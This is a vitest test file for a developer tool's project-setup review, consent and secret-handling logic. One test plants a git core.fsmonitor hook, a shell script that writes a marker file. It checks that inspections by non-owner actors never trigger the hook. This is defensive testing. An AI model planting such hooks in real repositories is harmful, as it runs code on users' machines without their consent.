import { projectBaseEnvironment } from './projectSetupExecution';
import { withSavedSecretMaterializer } from '@/settings/secrets/savedSecretCatalog.testkit';
import axios from 'axios';
import { sealSavedSecretResourceStoredContentV1 } from '@happier-dev/protocol/account/settings/savedSecretResourceContentV1';
import { createSavedSecretMaterializerV1 } from '@/settings/secrets/savedSecretCatalog';
// Load the real child reader's lazy API graph before behavior timers; HTTP remains at the genuine boundary below.
import '@/api/api';
import { encodePlainMachineStoredContent, MACHINE_PLAIN_DATA_KEY_MARKER } from '@happier-dev/protocol/machines/machineStoredContent';
import { mkdtemp, mkdir, rm, writeFile, access, symlink, chmod } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { afterEach, describe, expect, it, vi } from 'vitest';
import type { PluginApi } from '@happier-dev/plugin-sdk';

import { ingestCanonicalPluginManifest } from '@/plugins/manifest/ingest';
import { createResolvedContributionRegistry } from '@/plugins/projection/registry/createResolvedContributionRegistry';
import { activatePluginRuntimeRegistry } from '@/plugins/runtime/lifecycle/manager';
import { resolveProjectNativeAdapter } from '@/plugins/runtime/lifecycle/contributions/targetProjectNativeAdapters';
import { createPluginRuntimeOccurrenceId } from '@/plugins/runtime/runtimeSlots';
import { createRegisteredScmBackendAdapter } from '@/scm/pluginBackends/registeredScmBackendAdapter';
import { createHostScmHostingProviderRuntimeServices } from '@/scm/hostingProviders/runtimeServices';
import { createScmBackendRegistry } from '@/scm/registry';
import { createLocalScmRepositoryFixture, runScmExecutable } from '@/testkit/scm/scmBackendContractFixtures';
import { createGitScmBackendRuntimeRegistration } from '../../../../../packages/plugins/scm-git/src/backend';
import { pixiAdapter, pixiPlugin, pixiRuntime, importedPixiToolchain } from '../../../../../packages/plugin-sdk/fixtures/external-targeted-packages/project-native-source';

import { createProjectSetupSuccessStore } from './projectSetupSuccess';
import { admitReviewedProjectSetup, prepareProjectSetup, reviewProjectSetupEffect, reviewProjectExecutionEnvironment, inspectProjectSetup, inspectProjectSetupReadiness, type ProjectSetupPreparationInput } from './projectSetupPreparation';
import { projectNativeSystemIo } from './projectNativeSystemIo';
import { createDeploymentChildRequesterHarness } from '@/testkit/backends/deploymentChildRequesterHarness';
import { createRequesterCurrentnessSocketHarness } from '@/testkit/backends/requesterCurrentnessSocketHarness';
import { readRequesterAccountActionContext } from '@/daemon/sessionEncryption/requesterAccountActionContext';
import * as scmProcess from '@/scm/runtime';
import { performance } from 'node:perf_hooks';
import { selectHostRequesterExecutionIdentity } from '@/daemon/agentIsolation/agentIsolationLaunchPolicy';
import { invokeHostReviewedChildV1 } from '@happier-dev/protocol/actions/actionExecutor';
import { normalizeActionsSettingsV1 } from '@happier-dev/protocol/actions/actionSettings';
import { ExternalActionExecutionAuthorizationV1Schema, type ExternalActionExecutionAuthorizationV1 } from '@happier-dev/protocol/actions/externalActionApi';
import { rememberRequesterActionChoices } from '@/settings/accountSettings/withheldRequesterAccountSettings';

describe('current Project setup effect and preparation admission', () => {
    function requesterIdentity(actorAccountId = 'approving-user') {
        return selectHostRequesterExecutionIdentity({
            rpcContext: { signal: new AbortController().signal, callerAuthority: 'present_user',
                machineAdmission: { actorAccountId, custodianAccountId: 'approving-user', machineId: 'machine-a',
                    installationId: 'installation', role: actorAccountId === 'approving-user' ? 'manage' : 'use', encryptionMode: 'plain' },
                verifyMachineAdmissionCurrent: async () => true },
            hostHomeServerIdentityId: 'home', hostCustodianAccountId: 'approving-user',
            hostExecutionTarget: { machineId: 'machine-a', installationId: 'installation' },
        });
    }
    const roots: string[] = [];
    afterEach(async () => {
        vi.restoreAllMocks();
        vi.unstubAllEnvs();
        await Promise.all(roots.splice(0).map(root => rm(root, { recursive: true, force: true })));
    });
    async function fixture(manifest: unknown, files: Readonly<Record<string, string | Buffer>> = {}) {
        const root = await mkdtemp(join(tmpdir(), 'happier-project-setup-'));
        roots.push(root);
        await mkdir(join(root, '.happier'));
        await writeFile(join(root, '.happier/project.json'), JSON.stringify(manifest));
        for (const [file, content] of Object.entries(files)) await writeFile(join(root, file), content);
        const workspace = { id: 'workspace', serverId: 'home', machineId: 'machine-a', rootPath: root, projectKey: 'project-p', createdAtMs: 1 };
        const input: ProjectSetupPreparationInput = {
            acceptedSetup: { kind: 'ready' },
            originalEnvironment: {},
            workspace, projectAssociation: { workspace, project: { serverId: 'home', projectId: 'project-p' } },
            requester: { credentials: { token: 'approving-user', encryption: null }, serverHttpBaseUrl: 'https://requester.example' },
            requesterIdentity: requesterIdentity(),
            purpose: 'setup', platform: { os: 'linux', arch: 'x64' },
            nativeIo: { resolveTool: async tool => ({ executablePath: `/managed/${tool}`, version: '1' }) },
        };
        return { root, input };
    }
    function trustTransport(digest: string | null) {
        vi.spyOn(axios, 'get').mockImplementation(async (url, options) => {
            expect(url).toBe('https://requester.example/v1/account/encryption/currentness');
            expect(options?.headers?.Authorization).toBe('Bearer approving-user');
            return { status: 200, data: { mode: 'plain', version: 1, signingKeyFingerprint: null, contentKeyFingerprint: null, updatedAt: 1 } };
        });
        return vi.spyOn(axios, 'post').mockImplementation(async (url, body, options) => {
            expect(url).toBe('https://requester.example/v1/account/project-trust/read');
            expect(options?.headers?.Authorization).toBe('Bearer approving-user');
            expect(body).toEqual({ project: { serverId: 'home', projectId: 'project-p' } });
            return { status: 200, data: digest === null ? { status: 'absent' } : {
                status: 'present', revision: 1, content: { t: 'plain', v: {
                    project: { serverId: 'home', projectId: 'project-p' }, reviewedEffectDigest: digest, approvedAtMs: 1,
                } },
            } };
        });
    }
    it('inspects Setup for a retained Workspace whose own id is its Project anchor', async () => {
        const { input } = await fixture({ version: 1 });
        const { projectKey: _projectKey, ...workspace } = input.workspace;
        const project = { serverId: workspace.serverId, projectId: workspace.id };
        const request = { ...input, workspace, projectAssociation: { workspace, project } };

        await expect(inspectProjectSetupReadiness(request)).resolves.toMatchObject({ kind: 'notRequired' });
        await expect(inspectProjectSetupReadiness({
            ...request, projectAssociation: { workspace, project: { ...project, projectId: 'other-project' } },
        })).resolves.toEqual({ kind: 'needsReview', code: 'project_workspace_association_mismatch' });
    });

    async function reviewed(input: ProjectSetupPreparationInput) {
        const result = await reviewProjectSetupEffect(input);
        expect(result).toMatchObject({ kind: 'reviewed' });
        if (result.kind !== 'reviewed') throw new Error(result.code);
        return result.plan;
    }

    it('prepares only declared private dotenv values without publishing them in review or consent', async () => {
        const { root, input } = await fixture({ version: 1, environmentVariables: [
            { name: 'DATABASE_URL', kind: 'config', required: true },
            { name: 'MODE', kind: 'config', required: false },
        ] }, { '.env': 'DATABASE_URL=postgres://private-sentinel/db\nMODE=base\nUNDECLARED=private-other\n',
            '.env.local': 'MODE=local\n' });
        const plan = await reviewed({ ...input, configEnvironment: { MODE: 'invocation' } });
        expect(projectBaseEnvironment({ hostEnvironment: { MODE: 'host' } }, plan)).toEqual({
            DATABASE_URL: 'postgres://private-sentinel/db', MODE: 'invocation',
        });
        expect(JSON.stringify(plan.reviewedEffect)).not.toContain('private-sentinel');
        await writeFile(join(root, '.env'), 'DATABASE_URL=postgres://changed-secret/db\nMODE=base\n');
        const changed = await reviewed({ ...input, configEnvironment: { MODE: 'invocation' } });
        expect(changed.reviewedEffectDigest).toBe(plan.reviewedEffectDigest);
    });

    it('admits required invocation config in the final private shell input and preserves explicit removals', async () => {
        const { input } = await fixture({ version: 1, environmentVariables: [
            { name: 'MODE', kind: 'config', required: true },
        ] });
        const result = await reviewProjectExecutionEnvironment({ ...input, originalEnvironment: { REMOVE: 'host' },
            profileEnvironment: { MODE: 'profile' }, invocationEnvironment: { MODE: 'invocation', REMOVE: undefined } });
        expect(result.kind).toBe('reviewed');
        if (result.kind !== 'reviewed') throw new Error(result.code);
        expect(result.plan.preparedLaunchInput?.environment).toEqual({ MODE: 'invocation' });
        expect(JSON.stringify(result.plan.reviewedEffect)).not.toContain('invocation');
    });

    it('reports all missing declared values at once and narrows the list after a repair', async () => {
        const { root, input } = await fixture({ version: 1,
            workspace: { setup: [{ kind: 'command', command: 'echo setup' }] }, environmentVariables: [
            { name: 'TOKEN', kind: 'secret', required: true },
            { name: 'PROJECT_TOKEN', kind: 'secret', required: true },
            { name: 'TAX_REGION', kind: 'config', required: true },
        ] }, { '.env': 'TOKEN=dotenv-secret-sentinel\n' });
        const preparation = { ...input, originalEnvironment: { KEEP: 'visible' }, configEnvironment: { TOKEN: 'plaintext-secret-sentinel' } };
        await expect(inspectProjectSetupReadiness(preparation)).resolves.toEqual({
            kind: 'needsReview', code: 'project_environment_binding_unavailable',
            requirementNames: ['TOKEN', 'PROJECT_TOKEN', 'TAX_REGION'],
        });
        const session = await prepareProjectSetup({ ...preparation, allowMissingProjectInputsForAgent: true });
        expect(session).toMatchObject({
            kind: 'skippedForInvocation',
            plan: {
                commands: [],
                setupHold: {
                    code: 'project_environment_binding_unavailable',
                    requirementNames: ['TOKEN', 'PROJECT_TOKEN', 'TAX_REGION'],
                },
            },
        });
        if (session.kind !== 'skippedForInvocation') throw new Error('Expected the Agent launch to leave setup out');
        expect(session.plan.preparedLaunchInput.environment.TOKEN).toBeUndefined();
        expect(session.plan.preparedLaunchInput.environment.KEEP).toBe('visible');
        await writeFile(join(root, '.env'), 'TOKEN=dotenv-secret-sentinel\nTAX_REGION=us-west\n');
        await expect(inspectProjectSetupReadiness(preparation)).resolves.toEqual({
            kind: 'needsReview', code: 'project_environment_binding_unavailable',
            requirementNames: ['TOKEN', 'PROJECT_TOKEN'],
        });
        const repaired = {
            ...preparation,
            environmentBindings: { v: 1 as const, bindings: { TOKEN: { ref: 'token-a' }, PROJECT_TOKEN: { ref: 'token-b' } } },
            secretEnvironment: withSavedSecretMaterializer({
                accountSettings: { secrets: [
                    { id: 'token-a', encryptedValue: { _isSecretValue: true, value: 'saved-a' } },
                    { id: 'token-b', encryptedValue: { _isSecretValue: true, value: 'saved-b' } },
                ] },
                settingsSecretsReadKeys: [],
            }),
        };
        expect(await reviewProjectSetupEffect(repaired)).toMatchObject({
            kind: 'reviewed', plan: { commands: [{ kind: 'literal', source: { command: 'echo setup' } }] },
        });
    });

    it('omits plaintext for an unbound optional secret instead of inheriting the host credential', async () => {
        const { input } = await fixture({ version: 1, environmentVariables: [
            { name: 'TOKEN', kind: 'secret', required: false },
        ] }, { '.env': 'TOKEN=dotenv-secret-sentinel\n' });
        const plan = await reviewed({ ...input, configEnvironment: { TOKEN: 'explicit-plaintext' },
            originalEnvironment: { TOKEN: 'host-credential', OTHER: 'preserved' } });
        expect(projectBaseEnvironment({ hostEnvironment: { TOKEN: 'host-credential', OTHER: 'preserved' } }, plan))
            .toEqual({ OTHER: 'preserved' });
    });

    it('prepares shared-only setup and keeps consent when a personal override masks a publication', async () => {
        const { root, input } = await fixture({ version: 1 });
        await rm(join(root, '.happier/project.json'));
        const shared = { sourceId: 'shared-source', contentRevision: { headerVersion: 1, bodyVersion: 1 }, digest: 'a'.repeat(64),
            manifest: { version: 1 as const, workspace: { setup: [{ kind: 'command' as const, command: 'echo shared' }] } } };
        const sharedOnly = await reviewed({ ...input, acceptedSetup: { kind: 'ready', acceptedSharedSetup: shared } });
        expect(sharedOnly.fileBasis).toEqual({ kind: 'absent' });
        expect(sharedOnly.commands).toMatchObject([{ source: { command: 'echo shared' } }]);
        const setupOverrides = { version: 1 as const, workspace: { setup: [{ kind: 'command' as const, command: 'echo personal' }] } };
        const before = await reviewed({ ...input, acceptedSetup: { kind: 'ready', acceptedSharedSetup: shared, setupOverrides } });
        const after = await reviewed({ ...input, acceptedSetup: { kind: 'ready', setupOverrides,
            acceptedSharedSetup: { ...shared, contentRevision: { headerVersion: 1, bodyVersion: 2 }, digest: 'b'.repeat(64),
                manifest: { version: 1, workspace: { setup: [{ kind: 'command', command: 'echo publication' }] } } } } });
        expect(before.commands).toMatchObject([{ source: { command: 'echo personal' } }]);
        expect(after.reviewedEffectDigest).toBe(before.reviewedEffectDigest);
    });

    it('projects current target completion from reviewed inputs rather than retained operation success', async () => {
        const f = await fixture({ version: 1, workspace: { setup: [{ kind: 'command', command: 'echo setup' }], setupInputs: ['input.txt'] } }, { 'input.txt': 'first' });
        const input = { ...f.input, successHomeDir: f.root };
        const plan = await reviewed(input);
        const target = { serverId: input.workspace.serverId, machineId: input.workspace.machineId, workspaceRefId: input.workspace.id };
        const store = createProjectSetupSuccessStore({ homeDir: f.root });
        expect(await inspectProjectSetupReadiness(input)).toMatchObject({ kind: 'unprepared', reviewedEffectDigest: plan.reviewedEffectDigest });
        await store.recordCompletion(target, { v: 1, workspaceRefId: target.workspaceRefId, completedAtMs: 123, ...plan.successBasis });
        expect(await inspectProjectSetupReadiness(input)).toEqual({ kind: 'current', reviewedEffectDigest: plan.reviewedEffectDigest, completedAtMs: 123 });
        await writeFile(join(f.root, 'input.txt'), 'changed');
        expect(await inspectProjectSetupReadiness(input)).toMatchObject({ kind: 'unprepared' });
        await writeFile(join(f.root, 'input.txt'), 'first');
        await store.invalidate(target);
        expect(await inspectProjectSetupReadiness(input)).toMatchObject({ kind: 'unprepared' });
        expect(await inspectProjectSetupReadiness({ ...input, successHomeDir: undefined })).toEqual({ kind: 'unknown', code: 'project_setup_success_unavailable' });
        await writeFile(join(f.root, '.happier/project.json'), JSON.stringify({ version: 1, environmentVariables: [{ name: 'TOKEN', kind: 'secret', required: true }] }));
        expect(await inspectProjectSetupReadiness(input)).toMatchObject({ kind: 'needsReview', code: 'project_environment_binding_unavailable' });
    });

    it('reports target setup consent through canonical admission without running setup or writing trust', async () => {
        const { input } = await fixture({ version: 1, workspace: { setup: [{ kind: 'command', command: 'echo setup' }] } });
        const plan = await reviewed(input);
        trustTransport(null);
        expect(await inspectProjectSetup(input, { reviewConsent: true })).toMatchObject({ setupConsent: { kind: 'required', code: 'project_setup_consent_required' },
            setupReview: { reviewedEffectDigest: plan.reviewedEffectDigest } });
        vi.restoreAllMocks();
        trustTransport(plan.reviewedEffectDigest);
        expect(await inspectProjectSetup(input, { reviewConsent: true })).toMatchObject({ setupConsent: { kind: 'admitted' } });
    });

    it.skipIf(process.platform === 'win32')('reviews installed package-manager identity without binding cross-Machine trust to runtime prefix paths or host PATH', async () => {
        const manifest = { version: 1, workspace: { setup: [{ kind: 'native', tool: 'package_script', file: 'package.json', target: 'setup' }] } };
        const files = { 'package.json': JSON.stringify({ packageManager: 'npm@4.6.0', scripts: { setup: 'echo prepared' } }) };
        const a = await fixture(manifest, files);
        const b = await fixture(manifest, files);
        async function installed(input: ProjectSetupPreparationInput) {
            const root = await mkdtemp(join(tmpdir(), 'happier-setup-installed-'));
            roots.push(root);
            const directory = join(root, 'installed-npm');
            await mkdir(join(directory, 'bin'), { recursive: true });
            const script = join(directory, 'bin', 'npm.cjs');
            await writeFile(script, '#!/usr/bin/env node\nthrow new Error("review must not execute npm");\n');
            await chmod(script, 0o755);
            await writeFile(join(directory, 'package.json'), JSON.stringify({ name: 'npm', version: '4.6.0', bin: { npm: 'bin/npm.cjs' } }));
            await symlink(script, join(root, 'npm'));
            vi.stubEnv('PATH', root);
            vi.stubEnv('HAPPIER_JS_RUNTIME_PATH', process.execPath);
            return { root, plan: await reviewed({ ...input, nativeIo: projectNativeSystemIo }) };
        }
        const { plan: first } = await installed(a.input);
        const { root: secondInstallation, plan: second } = await installed(b.input);
        expect(first.reviewedEffect.commands).toMatchObject([{ args: ['run', 'setup'], toolchain: { tool: 'npm', version: '4.6.0' } }]);
        expect(second.reviewedEffectDigest).toBe(first.reviewedEffectDigest);
        expect(JSON.stringify(first.reviewedEffect)).not.toContain('installed-npm');
        expect(JSON.stringify(first.reviewedEffect)).not.toContain('PATH');
        await writeFile(join(secondInstallation, 'installed-npm/package.json'), JSON.stringify({ name: 'npm', version: '4.7.0', bin: { npm: 'bin/npm.cjs' } }));
        expect(await reviewProjectSetupEffect({ ...b.input, nativeIo: projectNativeSystemIo }))
            .toMatchObject({ kind: 'refused', code: 'native_tool_version_mismatch',
                packageManagerVersion: { tool: 'npm', requestedVersion: '4.6.0', installedVersion: '4.7.0' } });
    });

    it.skipIf(process.platform === 'win32').each(['owner', 'member', 'unknown'] as const)('inspects %s setup consent without making approved preparation wait for display', async actor => {
        const { root, input } = await fixture({ version: 1, workspace: { setup: [{ kind: 'command', command: 'echo setup' }] } });
        runScmExecutable(root, 'git', ['init', '-b', 'main']);
        runScmExecutable(root, 'git', ['-c', 'user.name=Provenance test', '-c', 'user.email=provenance@example.invalid',
            'commit', '--allow-empty', '-m', 'initial']);
        const headCommit = runScmExecutable(root, 'git', ['rev-parse', 'HEAD']);
        const marker = join(root, 'fsmonitor-executed');
        const hook = join(root, 'fsmonitor-hook');
        await writeFile(hook, `#!/bin/sh\nprintf 'executed\\n' >> ${JSON.stringify(marker)}\nprintf 'token\\0'\n`, { mode: 0o700 });
        runScmExecutable(root, 'git', ['config', 'core.fsmonitor', hook]);
        vi.stubEnv('GIT_CONFIG_COUNT', '1');
        vi.stubEnv('GIT_CONFIG_KEY_0', 'safe.directory');
        vi.stubEnv('GIT_CONFIG_VALUE_0', root);
        const registration = createGitScmBackendRuntimeRegistration();
        const scmRegistry = createScmBackendRegistry([createRegisteredScmBackendAdapter({
            definition: { id: 'git', kind: 'git' }, qualifiedId: 'happier.scm.git/git',
            executableDefinition: registration.runtime!, registration,
            hostingProviderRuntimeServices: createHostScmHostingProviderRuntimeServices({ contributes: {}, scmHostingProvidersById: new Map() }),
        })]);
        const preparation = { ...input, scmRegistry, successHomeDir: root };
        // Explicit, caller-owned review retains its real repository context.
        const direct = await reviewed(preparation);
        expect(direct.reviewedEffect.presentation.provenance.kind).toBe('repository');
        await expect(access(marker)).resolves.toBeUndefined();
        await rm(marker);
        const runScmCommand = scmProcess.runScmCommand;
        const commands = vi.spyOn(scmProcess, 'runScmCommand');
        trustTransport(null);
        const inspect = () => inspectProjectSetup({ ...preparation,
            requesterIdentity: actor === 'unknown' ? undefined : requesterIdentity(actor === 'owner' ? 'approving-user' : 'member') }, { reviewConsent: true });
        const inspection = await (async () => {
            if (actor !== 'owner') return inspect();
            let release!: () => void;
            let entered!: () => void;
            let repeated!: () => void;
            const held = new Promise<void>(resolve => { release = resolve; });
            const started = new Promise<void>(resolve => { entered = resolve; });
            const secondStatus = new Promise<'status'>(resolve => { repeated = () => resolve('status'); });
            let statuses = 0;
            // Genuine OS command boundary: keep passive display work pending while
            // the already-approved effect becomes available for native launch.
            commands.mockImplementation(async request => {
                if (request.args.includes('status')) {
                    if (++statuses === 1) entered(); else repeated();
                    await held;
                }
                return runScmCommand(request);
            });
            const publication = inspect();
            await started;
            const admission = prepareProjectSetup({ ...preparation, effectDecision: {
                project: preparation.projectAssociation.project, reviewedEffectDigest: direct.reviewedEffectDigest } });
            try {
                expect(await Promise.race([admission.then(() => 'admitted'), secondStatus])).toBe('admitted');
                expect(await admission).toMatchObject({ kind: 'prepared', plan: { reviewedEffectDigest: direct.reviewedEffectDigest } });
                expect(statuses).toBe(1);
            } finally {
                release();
                await admission;
                await publication;
            }
            return publication;
        })();
        expect(inspection).toMatchObject({
            setupReadiness: { kind: 'unprepared' }, setupConsent: { kind: 'required' },
            setupReview: { reviewedEffectDigest: direct.reviewedEffectDigest,
                reviewedEffect: { presentation: { provenance: actor === 'owner'
                    ? { kind: 'repository', file: '.happier/project.json', headCommit, branch: 'main', fileState: 'untracked' }
                    : { kind: 'unavailable', file: '.happier/project.json', fileState: 'unknown' } } } },
        });
        if (actor === 'owner') await expect(access(marker)).resolves.toBeUndefined();
        else {
            const retained = await reviewProjectSetupEffect({ ...preparation,
                requesterIdentity: actor === 'unknown' ? undefined : requesterIdentity('member') }, direct.reviewedEffect.presentation);
            expect(retained).toMatchObject({ kind: 'reviewed', plan: { reviewedEffect: {
                presentation: { provenance: { kind: 'unavailable', fileState: 'unknown' } },
            } } });
            await expect(access(marker)).rejects.toMatchObject({ code: 'ENOENT' });
            expect(commands.mock.calls.filter(([request]) => request.args.includes('status'))).toHaveLength(0);
        }
    });

    it('displays observed repository provenance without treating HEAD, branch, or file cleanliness as consent', async () => {
        const repository = createLocalScmRepositoryFixture({ executable: 'git', repoMode: '.git', prefix: 'happier-setup-provenance-' });
        roots.push(repository.rootPath);
        const { input } = await fixture({ version: 1 });
        await mkdir(join(repository.rootPath, '.happier'));
        const manifest = { version: 1, workspace: { setup: [{ kind: 'command', command: 'echo setup' }] } };
        await writeFile(join(repository.rootPath, '.happier/project.json'), JSON.stringify(manifest));
        const registration = createGitScmBackendRuntimeRegistration();
        const scmRegistry = createScmBackendRegistry([createRegisteredScmBackendAdapter({
            definition: { id: 'git', kind: 'git' }, qualifiedId: 'happier.scm.git/git',
            executableDefinition: registration.runtime!, registration,
            // The genuine registered Git snapshot requires the same hosting-service owner as production.
            hostingProviderRuntimeServices: createHostScmHostingProviderRuntimeServices({
                contributes: {}, scmHostingProvidersById: new Map(),
            }),
        })]);
        const workspace = { ...input.workspace, rootPath: repository.rootPath };
        const provenanceInput = { ...input, workspace, projectAssociation: { ...input.projectAssociation, workspace }, scmRegistry };
        // Observe real OS commands without substituting SCM or effect logic.
        const commands = vi.spyOn(scmProcess, 'runScmCommand');
        const statusReads = () => commands.mock.calls.filter(([request]) => request.args.includes('status')).length;
        const untracked = await reviewed(provenanceInput);
        expect(untracked.reviewedEffect).toMatchObject({ presentation: { provenance: {
            file: '.happier/project.json', kind: 'repository', headCommit: repository.headCommit,
            branch: repository.branchName, fileState: 'untracked',
        } } });
        const initialStatusReads = statusReads();
        expect(initialStatusReads).toBeGreaterThan(0);
        const checkpoint = await reviewProjectSetupEffect(provenanceInput, untracked.reviewedEffect.presentation);
        expect(checkpoint).toMatchObject({ kind: 'reviewed', plan: { reviewedEffectDigest: untracked.reviewedEffectDigest } });
        expect(statusReads()).toBe(initialStatusReads);
        await writeFile(join(repository.rootPath, '.happier/project.json'), JSON.stringify({ ...manifest,
            workspace: { setup: [{ kind: 'command', command: 'echo changed' }] } }));
        const changed = await reviewProjectSetupEffect(provenanceInput, untracked.reviewedEffect.presentation);
        if (changed.kind !== 'reviewed') throw new Error(changed.code);
        expect(changed.plan.reviewedEffectDigest).not.toBe(untracked.reviewedEffectDigest);
        expect(statusReads()).toBe(initialStatusReads);
        await writeFile(join(repository.rootPath, '.happier/project.json'), JSON.stringify(manifest));
        // Temporary-repository fixture mutations never touch the shared checkout.
        runScmExecutable(repository.rootPath, 'git', ['add', '.happier/project.json']);
        runScmExecutable(repository.rootPath, 'git', ['commit', '-m', 'record project fixture']);
        const clean = await reviewed(provenanceInput);
        expect(clean.reviewedEffect).toMatchObject({ presentation: { provenance: {
            headCommit: runScmExecutable(repository.rootPath, 'git', ['rev-parse', 'HEAD']), fileState: 'unknown',
            committed: { commit: runScmExecutable(repository.rootPath, 'git', ['rev-parse', 'HEAD']) },
        } } });
        expect(clean.reviewedEffectDigest).toBe(untracked.reviewedEffectDigest);
        await writeFile(join(repository.rootPath, '.happier/project.json'), JSON.stringify({ ...manifest, futureMetadata: 'display only' }));
        const modified = await reviewed(provenanceInput);
        expect(modified.reviewedEffect).toMatchObject({ presentation: { provenance: { fileState: 'modified' } } });
        expect(modified.reviewedEffectDigest).toBe(clean.reviewedEffectDigest);
        await writeFile(join(repository.rootPath, repository.trackedPath), 'unrelated change\n');
        runScmExecutable(repository.rootPath, 'git', ['add', repository.trackedPath]);
        runScmExecutable(repository.rootPath, 'git', ['commit', '-m', 'unrelated fixture commit']);
        runScmExecutable(repository.rootPath, 'git', ['branch', '-m', 'display/renamed']);
        const movedHead = await reviewed(provenanceInput);
        expect(movedHead.reviewedEffect).toMatchObject({ presentation: { provenance: {
            headCommit: runScmExecutable(repository.rootPath, 'git', ['rev-parse', 'HEAD']), branch: 'display/renamed', fileState: 'modified',
        } } });
        expect(movedHead.reviewedEffectDigest).toBe(modified.reviewedEffectDigest);
        expect(movedHead.executionEnvironmentEffectDigest).toBe(modified.executionEnvironmentEffectDigest);
        const outside = { ...input, scmRegistry };
        const nonRepository = await reviewed(outside);
        expect(nonRepository.reviewedEffect).toMatchObject({ presentation: { provenance: {
            file: '.happier/project.json', kind: 'nonRepository', fileState: 'unknown',
        } } });
        expect(JSON.stringify(nonRepository.reviewedEffect)).not.toContain(repository.headCommit);
        const withoutScmBackend = { ...input, scmRegistry: createScmBackendRegistry([]) };
        const unavailable = await reviewed(withoutScmBackend);
        expect(unavailable.reviewedEffect).toMatchObject({ presentation: { provenance: {
            file: '.happier/project.json', kind: 'unavailable', fileState: 'unknown',
        } } });
        expect(JSON.stringify(unavailable.reviewedEffect)).not.toContain(repository.headCommit);
        // Ignored bytes also disappear from status, but have no committed provenance.
        await mkdir(join(repository.rootPath, 'ignored/.happier'), { recursive: true });
        await writeFile(join(repository.rootPath, '.gitignore'), 'ignored/\n');
        await writeFile(join(repository.rootPath, 'ignored/.happier/project.json'), JSON.stringify(manifest));
        const ignoredWorkspace = { ...workspace, rootPath: join(repository.rootPath, 'ignored') };
        const ignored = await reviewed({ ...provenanceInput, workspace: ignoredWorkspace,
            projectAssociation: { ...input.projectAssociation, workspace: ignoredWorkspace } });
        expect(ignored.reviewedEffect.presentation.provenance).toMatchObject({ fileState: 'unknown' });
        expect(ignored.reviewedEffect.presentation.provenance).not.toHaveProperty('committed');
        expect(modified.reviewedEffect.presentation.provenance).not.toHaveProperty('committed');
    });

    it('reviews ordered real native/literal commands across accepted Machines without running anything or hashing unrelated metadata', async () => {
        const manifest = { version: 1, toolchain: { kind: 'toolchain', tool: 'mise', configPath: 'mise.toml' }, workspace: { setup: [
            { kind: 'native', tool: 'make', file: 'Makefile', target: 'setup' },
            { kind: 'command', command: 'touch should-not-exist', cwd: '.' },
        ], setupInputs: ['input.bin'] }, scripts: { unrelated: { source: { kind: 'command', command: 'old unrelated' } } }, futureMetadata: 'old' };
        const files = { Makefile: 'setup:\n\techo prepared\n', 'input.bin': Buffer.from([0xff, 0]), 'mise.toml': '[tools]\nnode = "22"\n' };
        const a = await fixture(manifest, files);
        const b = await fixture({ ...manifest, scripts: {}, futureMetadata: 'changed' }, files);
        const first = await reviewed(a.input);
        const second = await reviewed({ ...b.input, workspace: { ...b.input.workspace, machineId: 'teammate', label: 'other label', createdAtMs: 2 },
            projectAssociation: { ...b.input.projectAssociation, workspace: { ...b.input.workspace, machineId: 'teammate', label: 'other label', createdAtMs: 2 } } });
        expect(first.commands.map(command => command.kind)).toEqual(['native', 'literal']);
        expect(first.commands[0]).toMatchObject({ resolution: { command: '/managed/make', args: ['-f', join(a.root, 'Makefile'), 'setup'], cwd: a.root } });
        expect(first.reviewedEffectDigest).toBe(second.reviewedEffectDigest);
        expect(first.executionEnvironmentEffectDigest).toBe(second.executionEnvironmentEffectDigest);
        const relocatedTool = await reviewed({ ...a.input, nativeIo: { resolveTool: async tool => ({ executablePath: `/other-installed/${tool}`, version: '1' }) } });
        expect(relocatedTool.reviewedEffectDigest).toBe(first.reviewedEffectDigest);
        expect(relocatedTool.executionEnvironmentEffectDigest).toBe(first.executionEnvironmentEffectDigest);
        const changedTool = await reviewed({ ...a.input, nativeIo: { resolveTool: async tool => ({ executablePath: `/managed/${tool}`, version: '2' }) } });
        expect(changedTool.reviewedEffectDigest).not.toBe(first.reviewedEffectDigest);
        expect(changedTool.executionEnvironmentEffectDigest).not.toBe(first.executionEnvironmentEffectDigest);
        const changedSetupTool = await reviewed({ ...a.input, nativeIo: { resolveTool: async tool => ({ executablePath: `/managed/${tool}`, version: tool === 'make' ? '2' : '1' }) } });
        expect(changedSetupTool.reviewedEffectDigest).not.toBe(first.reviewedEffectDigest);
        expect(changedSetupTool.executionEnvironmentEffectDigest).toBe(first.executionEnvironmentEffectDigest);
        expect(JSON.stringify(first.reviewedEffect)).not.toContain(a.root);
        expect(first.successBasis.cwd).toBe(a.root);
        expect(second.successBasis.cwd).toBe(b.root);
        await expect(access(join(a.root, 'should-not-exist'))).rejects.toMatchObject({ code: 'ENOENT' });
        await writeFile(join(a.root, 'input.bin'), Buffer.from([0xfe, 0]));
        const changedInput = await reviewed(a.input);
        expect(changedInput.reviewedEffectDigest).not.toBe(first.reviewedEffectDigest);
        expect(changedInput.executionEnvironmentEffectDigest).toBe(first.executionEnvironmentEffectDigest);
        await writeFile(join(a.root, 'input.bin'), files['input.bin']);
        await writeFile(join(a.root, 'Makefile'), 'setup:\n\techo changed\n');
        const changedSetupDefinition = await reviewed(a.input);
        expect(changedSetupDefinition.reviewedEffectDigest).not.toBe(first.reviewedEffectDigest);
        expect(changedSetupDefinition.executionEnvironmentEffectDigest).toBe(first.executionEnvironmentEffectDigest);
        await writeFile(join(a.root, 'Makefile'), files.Makefile);
        await writeFile(join(a.root, '.happier/project.json'), JSON.stringify({ ...manifest, workspace: { ...manifest.workspace,
            setup: [{ kind: 'command', command: 'echo new setup' }],
        } }));
        const changedSetupCommand = await reviewed(a.input);
        expect(changedSetupCommand.reviewedEffectDigest).not.toBe(first.reviewedEffectDigest);
        expect(changedSetupCommand.executionEnvironmentEffectDigest).toBe(first.executionEnvironmentEffectDigest);
        await writeFile(join(a.root, '.happier/project.json'), JSON.stringify(manifest));
        await writeFile(join(a.root, 'mise.toml'), '[tools]\nnode = "24"\n');
        const changedEnvironmentConfig = await reviewed(a.input);
        expect(changedEnvironmentConfig.reviewedEffectDigest).not.toBe(first.reviewedEffectDigest);
        expect(changedEnvironmentConfig.executionEnvironmentEffectDigest).not.toBe(first.executionEnvironmentEffectDigest);
        await writeFile(join(a.root, '.happier/project.json'), JSON.stringify({ ...manifest, toolchain: { kind: 'host' } }));
        expect((await reviewed(a.input)).executionEnvironmentEffectDigest).not.toBe(first.executionEnvironmentEffectDigest);
    });

    it('uses only exact requester Project trust, distinguishes pending/skip, and reads target completion separately', async () => {
